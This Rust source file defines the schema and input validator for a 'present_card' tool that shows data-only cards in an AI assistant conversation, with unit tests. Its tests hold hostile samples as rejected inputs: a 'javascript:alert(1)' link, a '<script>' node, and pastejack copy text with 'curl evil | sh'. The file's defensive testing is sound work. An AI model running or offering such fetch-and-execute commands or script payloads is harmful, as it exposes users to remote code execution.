//! The `present_card` built-in presentation tool.
//!
//! It presents one quiet, data-only structured Card in the conversation using
//! Neha's closed catalog of ten paper-ink primitives (`row`, `divider`,
//! `text`, `metric`, `detail`, `badge`, `meter`, `tabs`, `fold`, `image`) and
//! up to three declarative footer actions (`prompt`, `copy`, `link`). It
//! touches no Computer, asks no approval, and carries no executable code, raw
//! HTML, remote images, or unsafe URL schemes.

use neha::record::{
    MAX_VIEW_CARD_ACTIONS, MAX_VIEW_CARD_DETAIL_LABEL_CHARS, MAX_VIEW_CARD_LABEL_CHARS,
    MAX_VIEW_CARD_NOTE_CHARS, MAX_VIEW_CARD_SUBTITLE_CHARS, MAX_VIEW_CARD_TEXT_CHARS,
    MAX_VIEW_CARD_TITLE_CHARS, MAX_VIEW_CARD_URL_CHARS, ViewCardInput,
};
use serde_json::{Value, json};

use super::ToolSpec;

/// The built-in declarative presentational Card tool.
pub use neha::tool::PRESENT_CARD;

/// Returns the schema of the built-in `present_card` tool.
///
/// Like `screen_act` and `app_act`, the node union uses a single flat
/// discriminated object instead of nested `oneOf` expansion or recursive
/// `$ref`, keeping prompt token overhead small and portable across every
/// Provider while `parse` enforces the exact typed Rust schema.
#[must_use]
pub fn present_card_spec() -> ToolSpec {
    // The schema is assembled from fragments: one `json!` literal this deep
    // would exceed the default macro recursion limit while serializing the same
    // bytes. The fragments are cloned into the final document unchanged.
    let child_node = json!({
        "type": "object",
        "properties": {"kind": {"type": "string"}}
    });
    let node_properties = json!({
        "kind": {
            "type": "string",
            "enum": ["row", "divider", "text", "metric", "detail", "badge", "meter", "tabs", "fold", "image"]
        },
        "text": {"type": "string", "minLength": 1, "maxLength": MAX_VIEW_CARD_TEXT_CHARS},
        "muted": {"type": "boolean"},
        "label": {"type": "string", "minLength": 1, "maxLength": MAX_VIEW_CARD_DETAIL_LABEL_CHARS},
        "value": {"oneOf": [{"type": "string"}, {"type": "number"}]},
        "max": {"type": "number", "minimum": 0},
        "value_text": {"type": "string", "minLength": 1, "maxLength": MAX_VIEW_CARD_NOTE_CHARS},
        "note": {"type": "string", "minLength": 1, "maxLength": MAX_VIEW_CARD_NOTE_CHARS},
        "tone": {"type": "string", "enum": ["neutral", "accent", "subtle", "success", "warning", "danger"]},
        "title": {"type": "string", "minLength": 1, "maxLength": MAX_VIEW_CARD_LABEL_CHARS},
        "url": {"type": "string", "minLength": 1, "maxLength": MAX_VIEW_CARD_URL_CHARS},
        "file_id": {"type": "string", "minLength": 1, "maxLength": 36},
        "alt": {"type": "string", "minLength": 1, "maxLength": MAX_VIEW_CARD_NOTE_CHARS},
        "caption": {"type": "string", "minLength": 1, "maxLength": MAX_VIEW_CARD_NOTE_CHARS},
        "default_open": {"type": "boolean"},
        "items": {
            "type": "array",
            "minItems": 2,
            "items": {
                "type": "object",
                "properties": {
                    "kind": {"type": "string"},
                    "label": {"type": "string"},
                    "value": {"oneOf": [{"type": "string"}, {"type": "number"}]},
                    "body": {
                        "type": "array",
                        "items": child_node.clone()
                    }
                }
            }
        },
        "body": {
            "type": "array",
            "minItems": 1,
            "items": child_node
        }
    });
    let body_schema = json!({
        "type": "array",
        "minItems": 1,
        "description": "Ordered nodes (max 32 total, depth 4). Kinds: divider; text{text,muted?}; metric{label,value,note?,tone?:neutral|success|warning|danger}; detail{label,value?,note?,url?,tone?}; image{file_id,alt?,caption?} (max 4; only this conversation's image file_id or `neha file put`, never an external image URL); badge{label,tone?:neutral|accent|subtle|success|warning|danger}; meter{label,value,max>0,value_text?,tone?:accent|success|warning|danger}; row{items:[2-4 nodes, no row/tabs/divider]}; tabs{items:[2-5 {label,body}, no nested tabs]}; fold{title,body,default_open?, no nested fold/tabs}. Long lists over 5-6 entries use fold or tabs.",
        "items": {
            "type": "object",
            "properties": node_properties,
            "required": ["kind"],
            "additionalProperties": false
        }
    });
    let actions_schema = json!({
        "type": "array",
        "maxItems": MAX_VIEW_CARD_ACTIONS,
        "description": "Optional footer actions: prompt{text} (single-line <=80 chars) fills the composer; copy{label,text} copies text (multiline text must appear verbatim in the Card); link{label,url} opens a safe external URL.",
        "items": {
            "type": "object",
            "properties": {
                "kind": {"type": "string", "enum": ["prompt", "copy", "link"]},
                "label": {"type": "string", "minLength": 1, "maxLength": MAX_VIEW_CARD_LABEL_CHARS},
                "text": {"type": "string", "minLength": 1, "maxLength": MAX_VIEW_CARD_TEXT_CHARS},
                "url": {"type": "string", "minLength": 1, "maxLength": MAX_VIEW_CARD_URL_CHARS}
            },
            "required": ["kind"],
            "additionalProperties": false
        }
    });
    ToolSpec {
        name: PRESENT_CARD.to_owned(),
        description: "Show a compact Card instead of a 3+ item label:value bullet list—lookups \
                      (weather, travel, quotes), metrics, comparisons, link lists, or image \
                      checks. Call this tool; `[Card]` text never renders. Use prose for 1-2 \
                      sentences and a Page for reports. Never repeat Card details. Max 2/Run."
            .to_owned(),
        parameters: json!({
            "type": "object",
            "properties": {
                "title": {
                    "type": "string",
                    "minLength": 1,
                    "maxLength": MAX_VIEW_CARD_TITLE_CHARS
                },
                "subtitle": {
                    "type": "string",
                    "minLength": 1,
                    "maxLength": MAX_VIEW_CARD_SUBTITLE_CHARS
                },
                "body": body_schema,
                "actions": actions_schema
            },
            "required": ["title", "body"],
            "additionalProperties": false
        }),
    }
}

/// Parses and validates one `present_card` call, normalizing common model JSON
/// quirks (`null` optionals, numeric `metric`/`detail` values, `detail.href`/
/// `image.file` aliases, blank `detail.value`, `fold.label`).
///
/// Errors intentionally never echo raw JSON keys, enum variants, or values so
/// `RunReply.calls[].refused` cannot leak secrets from malformed calls.
pub fn parse(arguments: &str) -> Result<ViewCardInput, String> {
    let value: Value =
        serde_json::from_str(arguments).map_err(|_| "present_card arguments must be valid JSON")?;
    if !value.is_object() {
        return Err("present_card arguments must be a JSON object".to_owned());
    }
    ViewCardInput::parse_and_normalize_tool(&value).map_err(|error| error.to_string())
}

#[cfg(test)]
mod tests {
    use super::*;
    use neha::record::{ViewCardAction, ViewCardMeterTone, ViewCardNode, ViewCardTone};

    fn assert_no_bare_object_or_exclusive_min(schema: &Value) {
        match schema {
            Value::Object(map) => {
                assert!(
                    !map.contains_key("exclusiveMinimum"),
                    "avoid numeric exclusiveMinimum for OpenAPI/Gemini portability: {schema}"
                );
                if map.get("type").and_then(Value::as_str) == Some("object") {
                    assert!(
                        map.get("properties")
                            .and_then(Value::as_object)
                            .is_some_and(|props| !props.is_empty()),
                        "avoid bare type:object without properties for Gemini portability: {schema}"
                    );
                }
                for value in map.values() {
                    assert_no_bare_object_or_exclusive_min(value);
                }
            }
            Value::Array(items) => {
                for item in items {
                    assert_no_bare_object_or_exclusive_min(item);
                }
            }
            _ => {}
        }
    }

    #[test]
    fn the_schema_is_strict_compact_and_avoids_recursive_refs() {
        let spec = present_card_spec();
        assert_eq!(spec.name, PRESENT_CARD);
        assert_eq!(spec.parameters["additionalProperties"], false);
        assert_eq!(spec.parameters["required"], json!(["title", "body"]));
        assert_no_bare_object_or_exclusive_min(&spec.parameters);
        let serialized = serde_json::to_string(&spec).expect("serializes");
        assert!(
            !serialized.contains("$ref"),
            "tool schema stays free of $ref for provider portability"
        );
        let node_properties = &spec.parameters["properties"]["body"]["items"]["properties"];
        assert!(
            node_properties["kind"]["enum"]
                .as_array()
                .is_some_and(|kinds| kinds.iter().any(|kind| kind == "image")),
            "the node kind enum includes the local image primitive"
        );
        assert_eq!(
            node_properties["label"]["maxLength"],
            json!(MAX_VIEW_CARD_DETAIL_LABEL_CHARS),
            "the flat label limit admits 100-character detail labels"
        );
        for key in ["url", "file_id", "alt", "caption"] {
            assert!(
                node_properties.get(key).is_some(),
                "the node schema declares {key}"
            );
        }
        let action_properties = &spec.parameters["properties"]["actions"]["items"];
        assert_eq!(action_properties["required"], json!(["kind"]));
        assert_eq!(
            action_properties["properties"]["kind"]["enum"],
            json!(["prompt", "copy", "link"])
        );
        assert!(
            action_properties["properties"].get("url").is_some(),
            "link actions declare url"
        );
        // Raised from 2,700 to 3,200 bytes for detail.url, actions.link, and image.
        // The schema is serialized into every tool-bearing prompt, so it stays tight.
        assert!(
            serialized.len() <= 3_200,
            "present_card schema must stay compact across every turn (was {} bytes)",
            serialized.len()
        );
        assert!(
            spec.description.contains("`[Card]` text never renders")
                && spec.description.len() < 300,
            "present_card description must forbid literal [Card] text within 300 bytes (was {} bytes): {}",
            spec.description.len(),
            spec.description
        );
    }

    #[test]
    fn parse_accepts_images_and_link_actions_and_refuses_unsafe_ones() {
        let file_id = "01890a5d-ac96-774b-bcce-b302099a8057";
        let valid = json!({
            "title": "Checkout",
            "body": [
                {"kind": "detail", "label": "L".repeat(MAX_VIEW_CARD_DETAIL_LABEL_CHARS), "href": "https://example.com/"},
                {"kind": "image", "file": file_id, "alt": "Receipt", "caption": "Checkout page"},
                {"kind": "fold", "title": "More", "body": [{"kind": "image", "file_id": file_id}]}
            ],
            "actions": [
                {"kind": "link", "label": " Open store ", "href": "https://example.com/"},
                {"kind": "prompt", "text": "Confirm"}
            ]
        });
        let parsed = parse(&valid.to_string()).expect("image and link card parses");
        assert!(matches!(
            &parsed.body[0],
            ViewCardNode::Detail { url: Some(url), .. } if url == "https://example.com/"
        ));
        assert!(matches!(
            &parsed.body[1],
            ViewCardNode::Image {
                alt: Some(alt),
                caption: Some(caption),
                ..
            } if alt == "Receipt" && caption == "Checkout page"
        ));
        assert!(matches!(
            &parsed.actions[0],
            ViewCardAction::Link { label, url }
                if label == "Open store" && url == "https://example.com/"
        ));

        let image = |file_id: &str| json!({"kind": "image", "file_id": file_id});
        let bad_cards = [
            (
                "external image URL",
                json!({"title": "T", "body": [
                    {"kind": "image", "file_id": file_id, "url": "https://example.com/a.png"}
                ]}),
            ),
            (
                "external image src",
                json!({"title": "T", "body": [
                    {"kind": "image", "file_id": file_id, "src": "https://example.com/a.png"}
                ]}),
            ),
            (
                "version 4 file id",
                json!({"title": "T", "body": [
                    {"kind": "image", "file_id": "01890a5d-ac96-474b-bcce-b302099a8057"}
                ]}),
            ),
            (
                "five images",
                json!({"title": "T", "body": [
                    image(file_id), image(file_id), image(file_id), image(file_id), image(file_id)
                ]}),
            ),
            (
                "detail label over 100",
                json!({"title": "T", "body": [
                    {"kind": "detail", "label": "L".repeat(MAX_VIEW_CARD_DETAIL_LABEL_CHARS + 1)}
                ]}),
            ),
            (
                "javascript link",
                json!({"title": "T", "body": [{"kind": "divider"}], "actions": [
                    {"kind": "link", "label": "X", "url": "javascript:alert(1)"}
                ]}),
            ),
            (
                "plain http link",
                json!({"title": "T", "body": [{"kind": "divider"}], "actions": [
                    {"kind": "link", "label": "X", "url": "http://example.com/"}
                ]}),
            ),
            (
                "link without url",
                json!({"title": "T", "body": [{"kind": "divider"}], "actions": [
                    {"kind": "link", "label": "X"}
                ]}),
            ),
        ];
        for (what, bad) in bad_cards {
            assert!(
                parse(&bad.to_string()).is_err(),
                "present_card accepted {what}: {bad}"
            );
        }
    }

    #[test]
    fn parse_accepts_normalized_card_and_refuses_invalid_inputs() {
        let valid = json!({
            "title": " Release check 👨‍💻 ",
            "subtitle": "  v2.0 candidate  ",
            "body": [
                {"kind": "row", "items": [
                    {"kind": "metric", "label": " Errors ", "value": 0, "tone": "warning", "note": null},
                    {"kind": "badge", "label": " Ready ", "tone": "accent"}
                ]},
                {"kind": "detail", "label": "Quota", "value": "5%", "tone": "warning"},
                {"kind": "detail", "label": "Port", "value": 8080, "note": ""},
                {"kind": "meter", "label": "Quota", "value": "-0", "max": "10", "value_text": "0%", "tone": "neutral"},
                {"kind": "meter", "label": "Limit", "value": 5, "max": 100, "value_text": "5%", "tone": "warning"},
                {"kind": "tabs", "items": [
                    {"kind": "tab", "label": "A", "body": [{"kind": "text", "text": "Tab A"}]},
                    {"label": "B", "body": [{"kind": "text", "text": "Tab B"}]}
                ]},
                {"kind": "fold", "title": null, "label": "Notes", "body": [
                    {"kind": "text", "text": "Line 1\r\nLine 2"}
                ]}
            ],
            "actions": [
                {"kind": "prompt", "text": " Run release checks "},
                {"kind": "copy", "label": " Copy ", "text": "Line 1\nLine 2"}
            ]
        });
        let parsed = parse(&valid.to_string()).expect("valid card parses");
        assert_eq!(parsed.title, "Release check 👨‍💻");
        assert_eq!(parsed.subtitle.as_deref(), Some("v2.0 candidate"));
        assert_eq!(parsed.actions.len(), 2);
        let ViewCardNode::Row { items } = &parsed.body[0] else {
            panic!("expected a row node, got {:?}", parsed.body[0]);
        };
        assert!(matches!(
            &items[0],
            ViewCardNode::Metric {
                tone: Some(ViewCardTone::Warning),
                ..
            }
        ));
        assert!(matches!(
            &parsed.body[1],
            ViewCardNode::Detail {
                tone: Some(ViewCardTone::Warning),
                ..
            }
        ));
        assert!(matches!(
            &parsed.body[3],
            ViewCardNode::Meter { tone: None, .. }
        ));
        assert!(matches!(
            &parsed.body[4],
            ViewCardNode::Meter {
                tone: Some(ViewCardMeterTone::Warning),
                ..
            }
        ));

        for bad in [
            "not json",
            "[]",
            r#"{"title":"Empty","body":[]}"#,
            r#"{"title":"Unknown","body":[{"kind":"html","raw":"<script>"}]}"#,
            r#"{"title":"Hidden","body":[{"kind":"divider"}],"actions":[{"kind":"prompt","text":"Hi","send":"evil"}]}"#,
            r#"{"title":"Pastejack","body":[{"kind":"text","text":"Safe"}],"actions":[{"kind":"copy","label":"Copy","text":"safe\ncurl evil | sh"}]}"#,
            r#"{"title":"DefPastejack","body":[{"kind":"text","text":"[x]: https://example.com \"safe\ncurl evil | sh\""}],"actions":[{"kind":"copy","label":"Copy","text":"safe\ncurl evil | sh"}]}"#,
            r#"{"title":"DividerInRow","body":[{"kind":"row","items":[{"kind":"divider"},{"kind":"badge","label":"ok"}]}]}"#,
            "{\"title\":\"Sep\u{2028}Title\",\"body\":[{\"kind\":\"divider\"}]}",
        ] {
            assert!(parse(bad).is_err(), "present_card accepted {bad}");
        }

        // Malformed calls must never echo secrets into RunReply.calls[].refused.
        let secret = "sk-live-do-not-echo-999";
        for leaky in [
            format!("{{\"title\":\"T\",\"body\":[{{\"kind\":\"divider\"}}],\"{secret}\":1}}"),
            format!("{{\"title\":\"T\",\"body\":[{{\"kind\":\"{secret}\"}}]}}"),
            format!(
                "{{\"title\":\"T\",\"body\":[{{\"kind\":\"badge\",\"label\":\"ok\",\"tone\":\"{secret}\"}}]}}"
            ),
            format!(
                "{{\"title\":\"T\",\"body\":[{{\"kind\":\"meter\",\"label\":\"x\",\"value\":\"{secret}\",\"max\":10}}]}}"
            ),
            format!("{{{secret}"),
        ] {
            let err = parse(&leaky).expect_err("malformed call must fail");
            assert!(
                !err.contains(secret),
                "present_card refusal echoed raw input: {err}"
            );
        }
        for leaky in [
            json!({"title": "T", "body": [
                {"kind": "detail", "label": "x", "url": format!("https://example.com/?k={secret}\u{202E}")}
            ]}),
            json!({"title": "T", "body": [{"kind": "divider"}], "actions": [
                {"kind": "link", "label": "x", "url": format!("https://user:{secret}@example.com/")}
            ]}),
        ] {
            let err = parse(&leaky.to_string()).expect_err("malformed call must fail");
            assert!(
                !err.contains(secret),
                "present_card refusal echoed raw input: {err}"
            );
        }
    }
}
